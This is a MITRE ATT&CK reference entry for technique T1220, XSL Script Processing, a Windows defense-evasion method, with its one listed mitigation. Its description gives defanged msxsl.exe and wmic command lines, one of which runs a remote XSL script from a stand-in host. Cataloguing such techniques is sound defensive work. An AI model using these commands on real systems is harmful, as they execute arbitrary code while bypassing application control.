---
source: "MITRE ATT&CK Enterprise STIX 2.1"
collection_version: "18.1"
attack_spec_version: "3.3.0"
domain: "enterprise-attack"
generated_at: "2026-04-28T11:17:44.598Z"
attack_id: "T1220"
stix_id: "attack-pattern--ebbe170d-aa74-4946-8511-9921243415a3"
type: "technique"
name: "XSL Script Processing"
url: "https://attack.mitre.org/techniques/T1220"
parent_attack_id: ""
parent_name: ""
mitigation_count: 1
subtechnique_count: 0
platforms:
  - "Windows"
tactics:
  - id: "TA0005"
    name: "Defense Evasion"
    shortname: "defense-evasion"
mitigations:
  - id: "M1038"
    name: "Execution Prevention"
---

# XSL Script Processing

## ATT&CK Identity

- ATT&CK ID: `T1220`
- STIX ID: `attack-pattern--ebbe170d-aa74-4946-8511-9921243415a3`
- Type: `technique`
- Domain: `enterprise-attack`
- Collection version: `18.1`
- ATT&CK spec version: `3.3.0`
- URL: <https://attack.mitre.org/techniques/T1220>
- Parent technique: none

## Tactics

| Tactic ID | Tactic | Shortname |
| --- | --- | --- |
| TA0005 | Defense Evasion | `defense-evasion` |

## Technique Description

Adversaries may bypass application control and obscure execution of code by embedding scripts inside XSL files. Extensible Stylesheet Language (XSL) files are commonly used to describe the processing and rendering of data within XML files. To support complex operations, the XSL standard includes support for embedded scripting in various languages.

Adversaries may abuse this functionality to execute arbitrary files while potentially bypassing application control. Similar to Trusted Developer Utilities Proxy Execution, the Microsoft common line transformation utility binary (msxsl.exe)  can be installed and used to execute malicious JavaScript embedded within local or remote (URL referenced) XSL files.  Since msxsl.exe is not installed by default, an adversary will likely need to package it with dropped files.  Msxsl.exe takes two main arguments, an XML source file and an XSL stylesheet. Since the XSL file is valid XML, the adversary may call the same XSL file twice. When using msxsl.exe adversaries may also give the XML/XSL files an arbitrary file extension.

Command-line examples:

* <code>msxsl.exe customers[.]xml script[.]xsl</code>
* <code>msxsl.exe script[.]xsl script[.]xsl</code>
* <code>msxsl.exe script[.]jpeg script[.]jpeg</code>

Another variation of this technique, dubbed “Squiblytwo”, involves using Windows Management Instrumentation to invoke JScript or VBScript within an XSL file. This technique can also execute local/remote scripts and, similar to its Regsvr32/ "Squiblydoo" counterpart, leverages a trusted, built-in Windows tool. Adversaries may abuse any alias in Windows Management Instrumentation provided they utilize the /FORMAT switch.

Command-line examples:

* Local File: <code>wmic process list /FORMAT:evil[.]xsl</code>
* Remote File: <code>wmic os get /FORMAT:”https[:]//example[.]com/evil[.]xsl”</code>

## Platforms And Requirements

| Field | Values |
| --- | --- |
| Platforms | Windows |
| Permissions required | None listed |
| Data sources | None listed |

## Mitigations

| Mitigation ID | Mitigation | Technique-specific note |
| --- | --- | --- |
| M1038 | Execution Prevention | If msxsl.exe is unnecessary, then block its execution to prevent abuse by adversaries. |

## Mitigation Details

### M1038 Execution Prevention

- Technique-specific note: If msxsl.exe is unnecessary, then block its execution to prevent abuse by adversaries.
- General mitigation description: Prevent the execution of unauthorized or malicious code on systems by implementing application control, script blocking, and other execution prevention mechanisms. This ensures that only trusted and authorized code is executed, reducing the risk of malware and unauthorized actions.
- URL: <https://attack.mitre.org/mitigations/M1038>

## Related Sub-techniques

_No child sub-techniques are mapped to this technique._

## Source

- Source dataset: MITRE ATT&CK Enterprise STIX 2.1
- Collection version: `18.1`
- Collection modified: `2025-11-13T14:00:00.188Z`
- Generated at: `2026-04-28T11:17:44.598Z`
- Raw STIX repository: <https://github.com/mitre-attack/attack-stix-data>
- Technique URL: <https://attack.mitre.org/techniques/T1220>

